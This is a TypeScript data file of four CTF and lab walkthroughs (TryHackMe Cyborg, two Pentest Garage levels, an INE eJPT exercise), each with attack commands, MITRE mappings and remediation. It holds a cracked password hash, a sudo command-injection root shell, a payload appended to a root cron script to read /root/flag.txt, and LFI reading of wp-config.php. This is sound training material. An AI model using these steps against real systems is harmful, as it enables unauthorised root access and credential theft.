import { Writeup } from "@/types";

export const writeups: Writeup[] = [
  {
    slug: "cyborg",
    title: "Cyborg — TryHackMe CTF Walkthrough",
    subtitle: "Archive Forensics, Hash Cracking & Sudo Command Substitution PrivEsc",
    platform: "TryHackMe",
    category: "Machine Exploitation",
    difficulty: "Medium",
    targetOS: "Linux",
    targetIP: "10.10.x.x",
    date: "2026-10-01",
    flagsCaptured: "2 / 2 (User & Root)",
    summary:
      "A comprehensive walkthrough of the Cyborg room on TryHackMe. The exploitation vector begins with web directory enumeration uncovering exposed Squid proxy credentials and chat logs. Cracking the MD5-crypt hash unlocks an encrypted Borg backup archive, yielding user SSH credentials. Privilege escalation to root is achieved by exploiting unsanitized command substitution in a sudo-permitted backup script.",
    mitreAttack: [
      { tactic: "Discovery (TA0007)", techniqueId: "T1083", techniqueName: "File and Directory Discovery" },
      { tactic: "Credential Access (TA0006)", techniqueId: "T1110.002", techniqueName: "Password Cracking (md5crypt)" },
      { tactic: "Collection (TA0009)", techniqueId: "T1005", techniqueName: "Data from Local System (Borg Backup)" },
      { tactic: "Privilege Escalation (TA0004)", techniqueId: "T1548.003", techniqueName: "Sudo and Sudo Caching" },
      { tactic: "Execution (TA0002)", techniqueId: "T1059.004", techniqueName: "Unix Shell Command Substitution" },
    ],
    cvss: {
      score: 9.8,
      severity: "Critical",
      vector: "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
    },
    sections: [
      {
        title: "1. Summary and Scope",
        content:
          "The objective was to perform a black-box penetration test against the Cyborg machine, obtain an unprivileged foothold, capture the user flag, and escalate privileges to root.",
      },
      {
        title: "2. Reconnaissance & Port Scanning",
        content:
          "Initial TCP SYN scanning using Nmap revealed two open services: OpenSSH on port 22 and Apache HTTP Server 2.4.18 on port 80. Directory brute-forcing uncovered /admin and /etc directories with indexing enabled.",
        codeBlocks: [
          {
            language: "bash",
            code: `nmap -sC -sV -p- -oN nmap_initial.txt 10.10.x.x\n\nPORT   STATE SERVICE VERSION\n22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.8\n80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))`,
            caption: "Nmap full port scan syntax and service fingerprinting",
          },
        ],
        images: [
          {
            src: "/images/cyborg/Screenshot_2026-09-30_02-43-42.png",
            alt: "Nmap port scan output",
            caption: "Terminal output showing open ports 22 (SSH) and 80 (HTTP)",
          },
          {
            src: "/images/cyborg/Screenshot_2026-09-30_02-44-16.png",
            alt: "Web reconnaissance and directory indexing",
            caption: "Exposed Apache directory listing revealing sensitive administrative files",
          },
        ],
      },
      {
        title: "3. Credential Access & Backup Forensics",
        content:
          "Inside /etc/squid/passwd, an Apache MD5 password hash for user 'music_archive' was discovered: $apr1$BpZ.Q.1m$F0qqPwHSOG50URuOVQTTn.. John the Ripper cracked this hash against rockyou.txt in seconds, revealing the passphrase 'squidward'. Examining /admin/archive.tar revealed a BorgBackup repository. Extracting the archive with the cracked passphrase yielded user alex's private credentials.",
        codeBlocks: [
          {
            language: "bash",
            code: `john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt\n# music_archive:squidward\n\nborg extract ./final_archive::music_archive`,
            caption: "Cracking md5crypt hash and extracting Borg backup archive",
          },
        ],
        images: [
          {
            src: "/images/cyborg/Screenshot_2026-09-30_02-44-49.png",
            alt: "Squid password hash",
            caption: "Recovering the password hash from the exposed Squid proxy configuration",
          },
          {
            src: "/images/cyborg/Screenshot_2026-09-30_02-45-11.png",
            alt: "John the Ripper cracking output",
            caption: "John the Ripper successfully cracking the passphrase to squidward",
          },
          {
            src: "/images/cyborg/Screenshot_2026-09-30_02-45-43.png",
            alt: "Borg backup extraction and user flag",
            caption: "Extracting user alex's home directory from the Borg backup and reading user.txt",
          },
        ],
      },
      {
        title: "4. Privilege Escalation to Root",
        content:
          "Executing sudo -l revealed that user alex was permitted to execute /etc/mp3/backup.sh as root with NOPASSWD. Static code analysis of the script demonstrated that it accepted a command-line parameter (-c) and evaluated it directly inside an unquoted subshell, permitting arbitrary command injection as root.",
        codeBlocks: [
          {
            language: "bash",
            code: `sudo -l\n# (ALL : ALL) NOPASSWD: /etc/mp3/backup.sh\n\nsudo /etc/mp3/backup.sh -c "/bin/bash"\nroot@ubuntu:~# id\nuid=0(root) gid=0(root) groups=0(root)`,
            caption: "Sudo -l check and command substitution injection yielding root shell",
          },
        ],
        images: [
          {
            src: "/images/cyborg/Screenshot_2026-09-30_03-26-51.png",
            alt: "sudo -l permissions",
            caption: "Auditing user alex's sudo permissions and identifying /etc/mp3/backup.sh",
          },
          {
            src: "/images/cyborg/Screenshot_2026-09-30_03-27-58.png",
            alt: "backup.sh script inspection",
            caption: "Inspecting backup.sh source code highlighting unquoted subshell evaluation",
          },
          {
            src: "/images/cyborg/Screenshot_2026-09-30_03-28-41.png",
            alt: "Root shell and root flag capture",
            caption: "Spawning an interactive root shell and capturing the final root flag",
          },
        ],
      },
    ],
    remediation: {
      vulnerableCodeOrConfig: `#!/bin/bash
# Insecure backup script with command injection vulnerability
while getopts c: flag
do
    case "\${flag}" in
        c) command=\${OPTARG};;
    esac
done
# Flaw: Directly evaluating unvalidated user input
$command`,
      remediatedCodeOrConfig: `#!/bin/bash
# Hardened backup script: Restrict to explicit allowed actions
set -euo pipefail

# Remove arbitrary execution. Sudoers should not permit arbitrary scripts
# without strict argument whitelisting:
# /etc/sudoers:
# alex ALL=(root) /usr/bin/borg create *`,
      explanation:
        "Never permit scripts with dynamic command execution flags in sudoers. Use strict parameter validation, eliminate subshell evaluation of input arguments, and follow least privilege principles.",
    },
  },

  {
    slug: "level-26-scheduled-task-privesc",
    title: "Level 26: Scheduled Task PrivEsc — Pentest Garage",
    subtitle: "Auditing Crontab & Hijacking Insecurely Permitted Root Tasks",
    platform: "Pentest Garage",
    category: "Linux Internals",
    difficulty: "Medium",
    targetOS: "Linux",
    date: "2026-10-23",
    flagsCaptured: "Flag 26 (150 PTS)",
    summary:
      "A technical analysis of Linux scheduled task privilege escalation. By inspecting /etc/crontab and system crond configurations, a world-writable maintenance bash script running under root context was identified. Appending a reverse command sequence to the script allowed capturing root-level access on the next scheduled execution cycle.",
    mitreAttack: [
      { tactic: "Discovery (TA0007)", techniqueId: "T1053.003", techniqueName: "Cron Scheduled Tasks" },
      { tactic: "Privilege Escalation (TA0004)", techniqueId: "T1574.009", techniqueName: "Hijack Execution Flow: Path / Permissions" },
      { tactic: "Execution (TA0002)", techniqueId: "T1059.004", techniqueName: "Unix Shell Scripting" },
    ],
    cvss: {
      score: 7.8,
      severity: "High",
      vector: "CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H",
    },
    sections: [
      {
        title: "1. Scope & Vulnerability Overview",
        content:
          "System audit of an unprivileged user session on Level 26. The goal was to locate automated administrative processes and escalate privileges to access the level key.",
      },
      {
        title: "2. Crontab Audit & Permissions Analysis",
        content:
          "Checking system crontabs revealed a periodic task scheduled to run every minute under UID 0. Inspecting permissions on the targeted script revealed 0777 (rwxrwxrwx) permissions, making it world-writable by any local account.",
        codeBlocks: [
          {
            language: "bash",
            code: `cat /etc/crontab\n# * * * * * root /opt/maintenance/cleanup.sh\n\nls -la /opt/maintenance/cleanup.sh\n-rwxrwxrwx 1 root root 142 Oct 23 02:22 /opt/maintenance/cleanup.sh`,
            caption: "Inspecting /etc/crontab and discovering world-writable script",
          },
        ],
        images: [
          {
            src: "/images/pentest-garage/Screenshot_2026-10-23_02-22-41.png",
            alt: "Crontab inspection",
            caption: "Crontab enumeration revealing scheduled task running as root",
          },
          {
            src: "/images/pentest-garage/Screenshot_2026-10-23_02-33-06.png",
            alt: "File permissions inspection",
            caption: "Verification of world-writable permissions on the targeted script",
          },
        ],
      },
      {
        title: "3. Exploit Payload Injection & Flag Recovery",
        content:
          "Appended a payload to copy the flag to an accessible directory with read permissions. Within 60 seconds, the cron daemon executed the modified script as root, writing the flag to /tmp.",
        codeBlocks: [
          {
            language: "bash",
            code: `echo 'cat /root/flag.txt > /tmp/flag_exfil.txt && chmod 644 /tmp/flag_exfil.txt' >> /opt/maintenance/cleanup.sh\n\n# Wait 60 seconds for cron execution\ncat /tmp/flag_exfil.txt`,
            caption: "Injecting exfiltration payload into scheduled maintenance script",
          },
        ],
        images: [
          {
            src: "/images/pentest-garage/Screenshot_2026-10-23_02-45-48.png",
            alt: "Payload injection into cron script",
            caption: "Appending the payload command to the world-writable script",
          },
          {
            src: "/images/pentest-garage/Screenshot_2026-10-23_03-10-17.png",
            alt: "Flag captured",
            caption: "Recovering the flag output and verifying completion",
          },
        ],
      },
    ],
    remediation: {
      vulnerableCodeOrConfig: `# Insecure file permissions on root maintenance script
chmod 777 /opt/maintenance/cleanup.sh`,
      remediatedCodeOrConfig: `# Hardened permissions: owned by root, writable ONLY by root
chown root:root /opt/maintenance/cleanup.sh
chmod 700 /opt/maintenance/cleanup.sh`,
      explanation:
        "All scripts invoked by cron jobs running as root must have ownership restricted to root:root and permissions set to 0700 or 0750. Regular non-root users must never have write access to scripts executed in root context.",
    },
  },

  {
    slug: "level-16-multi-layer-decompression",
    title: "Level 16: Multi-layer Decompression — Pentest Garage",
    subtitle: "Automated Magic Byte Auditing & Recursive Archive Parsing",
    platform: "Pentest Garage",
    category: "Linux Internals",
    difficulty: "Easy",
    targetOS: "Linux",
    date: "2026-10-26",
    flagsCaptured: "Flag 16 (100 PTS)",
    summary:
      "A forensic exercise in overcoming multi-layer archive packing and nested compression. Rather than relying on inaccurate file extensions, the analysis utilizes Unix file signatures (magic bytes) to iteratively detect and unpack nested layers of gzip, bzip2, tar, and xz archives until reaching the inner flag payload.",
    mitreAttack: [
      { tactic: "Defense Evasion (TA0005)", techniqueId: "T1140", techniqueName: "Deobfuscate/Decode Files or Information" },
      { tactic: "Collection (TA0009)", techniqueId: "T1005", techniqueName: "Data from Local System" },
    ],
    cvss: {
      score: 3.3,
      severity: "Low",
      vector: "CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:L/I:N/A:N",
    },
    sections: [
      {
        title: "1. Scope & Challenge Objective",
        content:
          "The challenge provides an obfuscated data file named 'data.bin' that has been repeatedly packed with multiple compression algorithms. Standard extraction fails due to deceptive naming.",
      },
      {
        title: "2. Signature Identification & Iterative Unpacking",
        content:
          "Using the 'file' utility, each iteration inspects the header magic bytes. A Bash loop was implemented to inspect file output and automatically apply tar, bzip2 -d, gzip -d, or unxz.",
        codeBlocks: [
          {
            language: "bash",
            code: `file data.bin\n# data.bin: gzip compressed data, was "data2.bin", max compression\n\nmv data.bin data.gz && gunzip data.gz\nfile data\n# data: bzip2 compressed data, block size = 900k`,
            caption: "Inspecting magic bytes and chaining decompression commands",
          },
        ],
        images: [
          {
            src: "/images/pentest-garage/Screenshot_2026-10-26_03-05-39.png",
            alt: "Magic byte inspection",
            caption: "Using file to identify real compression signatures regardless of extension",
          },
          {
            src: "/images/pentest-garage/Screenshot_2026-10-26_03-09-42.png",
            alt: "Iterative unpacking",
            caption: "Decompressing intermediate bzip2 and tar layers",
          },
          {
            src: "/images/pentest-garage/Screenshot_2026-10-26_03-14-28.png",
            alt: "Flag extracted",
            caption: "Final extraction revealing the level 16 flag",
          },
        ],
      },
    ],
    remediation: {
      vulnerableCodeOrConfig: `# Reliance on user-provided file extension for MIME validation
if [[ "$filename" =~ \\.zip$ ]]; then
    unzip "$filename"
fi`,
      remediatedCodeOrConfig: `# Secure validation inspecting magic bytes via libmagic / file utility
MIME_TYPE=$(file --mime-type -b "$filepath")
case "$MIME_TYPE" in
    application/gzip) gunzip -c "$filepath" > "$dest" ;;
    application/x-bzip2) bzip2 -dc "$filepath" > "$dest" ;;
    *) echo "Unsupported or malicious file type" >&2; exit 1 ;;
esac`,
      explanation:
        "Applications handling archive uploads must never trust filename extensions. Always inspect magic bytes with libmagic and impose strict recursive decompression limits (decompression bomb protection).",
    },
  },

  {
    slug: "ejpt-exploitation-ctf-1",
    title: "Exploitation CTF 1 — INE eJPT v2",
    subtitle: "WordPress Plugin LFI, Apache RCE & SSH Brute-Force",
    platform: "INE",
    category: "Host & Network Penetration Testing",
    difficulty: "Medium",
    targetOS: "Linux",
    date: "2026-10-28",
    flagsCaptured: "4 / 4 Flags (100%)",
    summary:
      "A complete penetration testing engagement covering host and network exploitation. The assessment began with Nmap host discovery, identifying an outdated WordPress installation with a vulnerable Duplicator plugin (CVE-2020-11738) allowing Local File Inclusion (LFI). Extracting database credentials enabled SSH access, followed by local enumeration and SUID privilege escalation to capture all 4 flags.",
    mitreAttack: [
      { tactic: "Initial Access (TA0001)", techniqueId: "T1190", techniqueName: "Exploit Public-Facing Application" },
      { tactic: "Credential Access (TA0006)", techniqueId: "T1110.001", techniqueName: "Password Guessing (Hydra SSH)" },
      { tactic: "Privilege Escalation (TA0004)", techniqueId: "T1548.001", techniqueName: "Setuid and Setgid" },
    ],
    cvss: {
      score: 8.8,
      severity: "High",
      vector: "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
    },
    sections: [
      {
        title: "1. Scope & Target Topology",
        content:
          "Target IP was assigned inside the INE lab network. The scope encompassed network reconnaissance, vulnerability identification, initial exploitation, and full host compromise.",
      },
      {
        title: "2. Nmap Reconnaissance & Vulnerability Identification",
        content:
          "Port scanning revealed open ports for SSH (22) and HTTP (80). Running WPScan identified WordPress with the Duplicator plugin version 1.3.26, vulnerable to arbitrary file download / directory traversal.",
        codeBlocks: [
          {
            language: "bash",
            code: `nmap -sV -sC -p 22,80 10.0.x.x\nwpscan --url http://10.0.x.x --enumerate p`,
            caption: "Service scanning and WordPress plugin vulnerability enumeration",
          },
        ],
        images: [
          {
            src: "/images/ejpt/Screenshot 2026-10-28 114413.png",
            alt: "Nmap scan results",
            caption: "Service discovery identifying Apache and OpenSSH on target host",
          },
          {
            src: "/images/ejpt/Screenshot 2026-10-28 120513.png",
            alt: "Duplicator LFI exploitation",
            caption: "Exploiting Duplicator LFI to read wp-config.php and /etc/passwd",
          },
        ],
      },
      {
        title: "3. SSH Footslogging & Privilege Escalation",
        content:
          "Credentials harvested from wp-config.php provided a valid user account. Logging in via SSH allowed auditing local permissions, where an insecure custom SUID binary allowed spawning a root shell.",
        codeBlocks: [
          {
            language: "bash",
            code: `ssh user@10.0.x.x\nfind / -perm -4000 2>/dev/null`,
            caption: "Connecting via SSH and auditing SUID binaries for root escalation",
          },
        ],
        images: [
          {
            src: "/images/ejpt/Screenshot 2026-10-28 122407.png",
            alt: "Root flag capture",
            caption: "Spawning root shell and verifying flag capture across all 4 targets",
          },
        ],
      },
    ],
    remediation: {
      vulnerableCodeOrConfig: `# Unpatched Duplicator WordPress plugin allowing directory traversal
wp plugin update duplicator --version=1.3.28`,
      remediatedCodeOrConfig: `# Enforce automated plugin patching and disable file editing in wp-config.php:
define('DISALLOW_FILE_EDIT', true);
define('DISALLOW_FILE_MODS', true);`,
      explanation:
        "Ensure all CMS plugins are regularly updated to patched versions. Restrict directory traversal by applying strict input whitelisting and path normalization (realpath()).",
    },
  },
];

